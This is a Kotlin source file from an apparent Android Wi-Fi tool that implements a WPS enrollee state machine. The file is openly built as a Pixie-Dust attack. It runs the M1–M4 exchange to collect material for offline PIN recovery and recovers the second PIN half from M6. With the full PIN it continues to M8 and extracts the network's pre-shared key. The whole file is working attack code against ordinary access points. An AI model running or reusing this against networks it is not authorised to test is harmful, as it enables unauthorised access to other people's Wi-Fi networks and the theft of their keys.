package com.whyfi.app.usbmon

import java.security.SecureRandom

/**
 * The WPS enrollee state machine (Pixie-Dust round, plan Task 4): drives
 * the EAP/WSC exchange over frames the caller sends and receives. Two runs:
 * a PROBE (M1→M2→M3→M4, then stop — [Step.ProbeDone] carries the material
 * for the offline PIN attack) and, with a known PIN, the FULL run to M8
 * (the network key). Pure JVM: the caller (the service) owns the radio.
 *
 * 802.11 association frames are the caller's business (native); this level
 * sees EAPOL-EAP payloads only.
 */
class WpsEnrollee(
    private val ourMac: ByteArray,
    private val apMac: ByteArray,
    private val ssid: String,
    /** Known FIRST half (from a probe): this run reaches M6 and yields the
     *  second half ([Step.PinDone]). */
    private val knownFirstHalf: String? = null,
    /** Known FULL pin: this run reaches M8 and yields the PSK. */
    private val knownPin: String? = null,
) {
    private val random = SecureRandom()

    sealed interface Step {
        /** Frames (EAPOL-EAP payloads) to transmit. */
        data class Send(val frames: List<ByteArray>) : Step
        /** The probe finished: recover the FIRST half from [material]. */
        data class ProbeDone(val material: WpsPixie.Material) : Step
        /** The second half is recovered: the full PIN is known (exchange
         *  NACKed — a fresh run with [WpsEnrollee] and the full PIN gets
         *  the PSK from M8). */
        data class PinDone(val pin: String) : Step
        /** The full run finished. */
        data class Finished(val pin: String?, val psk: String?) : Step
        data class Failed(val reason: String) : Step
    }

    private enum class Phase { START, IDENTITY, M1, M2, M3, M4, M5, M6, M7, M8 }

    private var phase = Phase.START
    private var eapId = 0
    private var kp = WpsCrypto.dhKeyPair()
    private var eNonce = ByteArray(16).also { random.nextBytes(it) }
    private var eSNonce1 = ByteArray(16).also { random.nextBytes(it) }
    private var eSNonce2 = ByteArray(16).also { random.nextBytes(it) }
    private var keys: WpsCrypto.Keys? = null
    private var z: ByteArray? = null
    private var pkr: ByteArray? = null
    private var rNonce: ByteArray? = null

    fun start(): Step {
        phase = Phase.IDENTITY
        return Step.Send(listOf(Wps.eapolEap(Wps.eapIdentityResponse(Wps.ENROLLEE_IDENTITY, ourMac))))
    }

    fun onFrame(frame: ByteArray): Step {
        val eap = Wps.parseEapolEap(frame) ?: return Step.Send(emptyList())
        return when (eap.code) {
            Wps.EAP_REQUEST -> onRequest(eap)
            else -> Step.Send(emptyList())
        }
    }

    private fun onRequest(eap: Wps.EapFrame): Step {
        return when (eap.type) {
        Wps.EAP_IDENTITY -> {
            // The AP asks for identity again mid-exchange; resend ours.
            Step.Send(listOf(Wps.eapolEap(Wps.eapIdentityResponse(Wps.ENROLLEE_IDENTITY, ourMac))))
        }
        Wps.EAP_EXPANDED -> {
            val (op, payload) = Wps.parseWscExpanded(eap.data)
                ?: return Step.Failed("Unparseable WSC message")
            when (op) {
                Wps.WSC_START -> {
                    eapId = eap.id
                    val m1 = Wps.buildM1(mac = ourMac, uuid = uuid(), nonce = eNonce, publicKey = kp.publicKey)
                    phase = Phase.M2
                    Step.Send(listOf(wscResponse(Wps.WSC_MSG, m1)))
                }
                Wps.WSC_MSG -> onWscMessage(payload)
                Wps.WSC_NACK -> Step.Failed("The AP rejected the exchange (NACK)")
                Wps.WSC_DONE -> Step.Finished(knownPin, null)
                else -> Step.Send(emptyList())
            }
        }
        else -> Step.Send(emptyList())
        }
    }

    private fun onWscMessage(payload: ByteArray): Step {
        val tlvs = Wps.parseTlvs(payload) ?: return Step.Failed("Malformed WSC TLVs")
        // Defensive message type (a hostile/short TLV must not crash) and
        // PHASE-gated dispatch (review: an out-of-order message must not
        // reach a handler whose keys it presumes).
        val type = tlvs[Wps.TLV_MSG_TYPE]?.takeIf { it.isNotEmpty() }?.get(0)?.toInt()
        return when (type) {
            Wps.MSG_TYPE_M2 -> if (phase == Phase.M2) onM2(tlvs) else Step.Send(emptyList())
            Wps.MSG_TYPE_M4 -> if (phase == Phase.M4) onM4(tlvs) else Step.Send(emptyList())
            Wps.MSG_TYPE_M6 -> if (phase == Phase.M6) onM6(tlvs) else Step.Send(emptyList())
            Wps.MSG_TYPE_M8 -> if (phase == Phase.M8) onM8(tlvs, payload) else Step.Send(emptyList())
            else -> Step.Send(emptyList())
        }
    }

    private fun wscResponse(op: Int, payload: ByteArray): ByteArray =
        Wps.eapolEap(Wps.eapWsc(eapId, op, payload, Wps.EAP_RESPONSE))

    private fun onM2(tlvs: Map<Int, ByteArray>): Step {
        rNonce = tlvs[Wps.TLV_REGISTRAR_NONCE] ?: return Step.Failed("M2 without registrar nonce")
        pkr = tlvs[Wps.TLV_PUBLIC_KEY] ?: return Step.Failed("M2 without public key")
        z = WpsCrypto.dhSecret(kp.privateKey, pkr!!)
        keys = WpsCrypto.deriveKeys(
            macA = ourMac, macB = apMac, nonceA = eNonce, nonceB = rNonce!!,
            privateKey = java.math.BigInteger(1, kp.privateKey), peerPub = pkr!!,
            pubA = kp.publicKey, pubB = pkr!!,
        )
        val pin = knownPin ?: (knownFirstHalf?.plus("0000") ?: "00000000")
        val eHash1 = WpsCrypto.eHash1(keys!!, eSNonce1, pin.substring(0, 4).toByteArray(),
            kp.publicKey, pkr!!, z!!)
        val eHash2 = WpsCrypto.eHash2(keys!!, eSNonce2, pin.substring(4).toByteArray(),
            kp.publicKey, pkr!!, z!!)
        val m3 = Wps.buildTlvs(mapOf(
            Wps.TLV_MSG_TYPE to byteArrayOf(Wps.MSG_TYPE_M3.toByte()),
            Wps.TLV_E_HASH1 to eHash1,
            Wps.TLV_E_HASH2 to eHash2,
            Wps.TLV_E_SNONCE1 to wrap(eSNonce1),
        ))
        phase = Phase.M4
        return Step.Send(listOf(wscResponse(Wps.WSC_MSG, m3)))
    }

    private fun onM4(tlvs: Map<Int, ByteArray>): Step {
        val k = keys ?: return Step.Failed("Exchange not started")
        val rHash1 = tlvs[Wps.TLV_R_HASH1]?.takeIf { it.size == 32 }
            ?: return Step.Failed("M4 without R-Hash1")
        val encr = tlvs[Wps.TLV_ENC_SETTINGS] ?: return Step.Failed("M4 without EncrSettings")
        val plain = WpsCrypto.unwrapEncryptedSettings(k, encr)
            ?: return Step.Failed("M4 EncrSettings undecryptable")
        val inner = Wps.parseTlvs(plain) ?: return Step.Failed("M4 EncrSettings malformed")
        val rSNonce1 = inner[Wps.TLV_R_SNONCE1]?.takeIf { it.size == 16 }
            ?: return Step.Failed("M4 without R-SNonce1")
        lastRHash1 = rHash1
        lastRSNonce1 = rSNonce1
        val expectedFirstHalf = (knownPin ?: knownFirstHalf)?.substring(0, 4)
        if (expectedFirstHalf != null) {
            // Full or half-known run: the registrar PROVES knowledge of the
            // first PIN half (review: an evil twin without the PIN cannot
            // advance the exchange past M4 in any run mode).
            if (!WpsCrypto.rHashVerify(k, rHash1, rSNonce1,
                    expectedFirstHalf.toByteArray(), kp.publicKey, pkr!!, z!!))
                return Step.Failed("M4 R-Hash1 does not prove the PIN")
        }
        if (knownPin == null && knownFirstHalf == null) {
            // Probe run: hand the FIRST-half material to the offline attack.
            return Step.ProbeDone(
                WpsPixie.Material(
                    keys = k, pke = kp.publicKey, pkr = pkr!!, dhKey = z!!,
                    rHash1 = rHash1, rHash2 = ByteArray(32), // M6's, unknown yet
                    rSNonce1 = rSNonce1, rSNonce2 = ByteArray(16),
                ),
            )
        }
        // Half-known or full run: M5 with our wrapped E-SNonce1 (the AP
        // verifies E-Hash1 — true, the first half is known).
        val m5 = Wps.buildTlvs(mapOf(
            Wps.TLV_MSG_TYPE to byteArrayOf(Wps.MSG_TYPE_M5.toByte()),
            Wps.TLV_E_SNONCE1 to wrap(eSNonce1),
        ))
        phase = Phase.M6
        return Step.Send(listOf(wscResponse(Wps.WSC_MSG, m5)))
    }

    private fun onM6(tlvs: Map<Int, ByteArray>): Step {
        val k = keys ?: return Step.Failed("Exchange not started")
        val rHash2 = tlvs[Wps.TLV_R_HASH2]?.takeIf { it.size == 32 }
            ?: return Step.Failed("M6 without R-Hash2")
        val encr = tlvs[Wps.TLV_ENC_SETTINGS] ?: return Step.Failed("M6 without EncrSettings")
        val plain = WpsCrypto.unwrapEncryptedSettings(k, encr)
            ?: return Step.Failed("M6 EncrSettings undecryptable")
        val inner = Wps.parseTlvs(plain) ?: return Step.Failed("M6 EncrSettings malformed")
        val rSNonce2 = inner[Wps.TLV_R_SNONCE2]?.takeIf { it.size == 16 }
            ?: return Step.Failed("M6 without R-SNonce2")
        if (knownPin != null &&
            !WpsCrypto.rHashVerify(k, rHash2, rSNonce2,
                knownPin.substring(4).toByteArray(), kp.publicKey, pkr!!, z!!))
            return Step.Failed("M6 R-Hash2 does not prove the PIN")
        if (knownPin == null) {
            // Half-known run: recover the second half from M6's material and
            // end the exchange (M7 would need the full pin).
            val material = WpsPixie.Material(
                keys = k, pke = kp.publicKey, pkr = pkr!!, dhKey = z!!,
                rHash1 = lastRHash1 ?: ByteArray(32), rHash2 = rHash2,
                rSNonce1 = lastRSNonce1 ?: ByteArray(16), rSNonce2 = rSNonce2,
            )
            val second = WpsPixie.recoverHalf(material, rHash2, rSNonce2)
                ?: return Step.Failed("Second half not recoverable from M6")
            return Step.PinDone(knownFirstHalf!! + second)
        }
        lastMaterial = WpsPixie.Material(
            keys = keys!!, pke = kp.publicKey, pkr = pkr!!, dhKey = z!!,
            rHash1 = lastRHash1 ?: ByteArray(32), rHash2 = rHash2,
            rSNonce1 = lastRSNonce1 ?: ByteArray(16), rSNonce2 = rSNonce2,
        )
        val m7 = Wps.buildTlvs(mapOf(
            Wps.TLV_MSG_TYPE to byteArrayOf(Wps.MSG_TYPE_M7.toByte()),
            Wps.TLV_E_SNONCE2 to wrap(eSNonce2),
        ))
        lastSentM7 = m7
        phase = Phase.M8
        return Step.Send(listOf(wscResponse(Wps.WSC_MSG, m7)))
    }

    /** The M8 authenticator covers our M7 and the AP's M8 (each with its
     *  Authenticator TLV absent) — an evil twin that proved the PIN but
     *  lies in the settings still fails here (review). Bench-truth item:
     *  the exact chaining input is corrected against real AP frames. */
    private fun onM8(tlvs: Map<Int, ByteArray>?, rawM8: ByteArray): Step {
        val k = keys ?: return Step.Failed("Exchange not started")
        val encr = tlvs?.get(Wps.TLV_ENC_SETTINGS) ?: return Step.Failed("M8 without EncrSettings")
        val theirAuth = tlvs[Wps.TLV_AUTHENTICATOR]?.takeIf { it.size == 8 }
            ?: return Step.Failed("M8 without Authenticator")
        val m8NoAuth = stripTlv(rawM8, Wps.TLV_AUTHENTICATOR)
        val expect = WpsCrypto.hmac256(k.authKey, lastSentM7 + m8NoAuth).copyOf(8)
        if (!java.security.MessageDigest.isEqual(theirAuth, expect))
            return Step.Failed("M8 Authenticator mismatch")
        val plain = WpsCrypto.unwrapEncryptedSettings(k, encr)
            ?: return Step.Failed("M8 EncrSettings undecryptable")
        val inner = Wps.parseTlvs(plain) ?: return Step.Failed("M8 EncrSettings malformed")
        val psk = inner[Wps.TLV_NETWORK_KEY]?.toString(Charsets.UTF_8)
        return Step.Finished(knownPin, psk)
    }

    /** One TLV cut out of a raw TLV stream. */
    private fun stripTlv(raw: ByteArray, id: Int): ByteArray {
        var out = ByteArray(0)
        var i = 0
        while (i + 4 <= raw.size) {
            val t = ((raw[i].toInt() and 0xff) shl 8) or (raw[i + 1].toInt() and 0xff)
            val len = ((raw[i + 2].toInt() and 0xff) shl 8) or (raw[i + 3].toInt() and 0xff)
            if (i + 4 + len > raw.size) break
            if (t != id) out += raw.copyOfRange(i, i + 4 + len)
            i += 4 + len
        }
        return out
    }

    // Full-run bookkeeping so Finished can also verify the pin from M6's
    // material if asked.
    private var lastMaterial: WpsPixie.Material? = null
    private var lastRSNonce2: ByteArray? = null
    private var lastSentM7: ByteArray = ByteArray(0)
    private var lastRHash1: ByteArray? = null
    private var lastRSNonce1: ByteArray? = null

    private fun wrap(nonce: ByteArray): ByteArray =
        WpsCrypto.wrapEncryptedSettings(keys!!, byteArrayOf(0x10, 0x3F.toByte(), 0, 16) + nonce)

    private fun uuid(): ByteArray = ByteArray(16).also { random.nextBytes(it) }

}
